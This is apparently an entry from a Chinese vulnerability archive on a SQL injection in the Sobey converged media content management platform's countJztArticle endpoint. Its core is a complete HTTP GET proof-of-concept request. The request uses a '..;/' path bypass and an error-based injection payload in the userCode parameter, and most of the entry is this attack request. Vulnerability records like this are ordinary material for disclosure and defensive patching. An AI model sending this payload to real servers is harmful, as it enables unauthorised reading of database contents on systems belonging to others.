---
title: 索贝融合媒体内容管理平台 countJztArticle SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 索贝
product: 索贝融合媒体内容管理平台
published: '2025-09-16'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1967908593973989376
biupoc_url: https://poc.biu.life/ti/YrmFfLJHXgMAOLnJW8caAPjFCOaY6Cb0fBah9idTExGhB5QvbJP24TDIPfd2tmzSVUFwjEGT53KAbXexw_4fBQXB3rrtjU6fPRtghm6jkNCP5em3g4wEgNL5nuFKUgI
references:
- https://cn-sec.com/archives/4499478.html
- https://mrxn.net/jswz/sobey-statistics-countJztMonthsDetailArticle-sqli.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%88%90%E9%83%BD%E7%B4%A2%E8%B4%9D%E6%95%B0%E7%A0%81%E7%A7%91%E6%8A%80/%E7%B4%A2%E8%B4%9D%E8%9E%8D%E5%AA%92%E4%BD%93search%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/sobey-Jzt-statistics-countJztArticleGroupByChannel2-sqli.html
- https://mrxn.net/jswz/sobey-count-catalogArticles-sqli.html
- https://blog.csdn.net/xc_214/article/details/143971935
---

# 索贝融合媒体内容管理平台 countJztArticle SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YrmFfLJHXgMAOLnJW8caAPjFCOaY6Cb0fBah9idTExGhB5QvbJP24TDIPfd2tmzSVUFwjEGT53KAbXexw_4fBQXB3rrtjU6fPRtghm6jkNCP5em3g4wEgNL5nuFKUgI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：索贝融合媒体内容管理平台
- **收录日期**：2025-09-16
- **PoC 状态**：Public

## 描述

索贝融合媒体内容管理平台 countJztArticle SQL注入漏洞

## PoC

```http
GET /sobey-mchEditor/js/..;/mch/Jzt/statistics/countJztArticle?siteCode=&token=&userCode=admin&channelId=1&isRenYuan=1&userCode=1'+AND+GTID_SUBSET(CONCAT(0x7e,(SELECT+(ELT(1709=1709,1))),md5(1)),1709)and+'1'='1 HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36
```

独立文件：[`pocs/2025/2025_索贝融合媒体内容管理平台-countjztarticle-sql注入漏洞.http`](../../pocs/2025/2025_索贝融合媒体内容管理平台-countjztarticle-sql注入漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1967908593973989376
- https://cn-sec.com/archives/4499478.html
- https://mrxn.net/jswz/sobey-statistics-countJztMonthsDetailArticle-sqli.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%88%90%E9%83%BD%E7%B4%A2%E8%B4%9D%E6%95%B0%E7%A0%81%E7%A7%91%E6%8A%80/%E7%B4%A2%E8%B4%9D%E8%9E%8D%E5%AA%92%E4%BD%93search%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/sobey-Jzt-statistics-countJztArticleGroupByChannel2-sqli.html
- https://mrxn.net/jswz/sobey-count-catalogArticles-sqli.html
- https://blog.csdn.net/xc_214/article/details/143971935
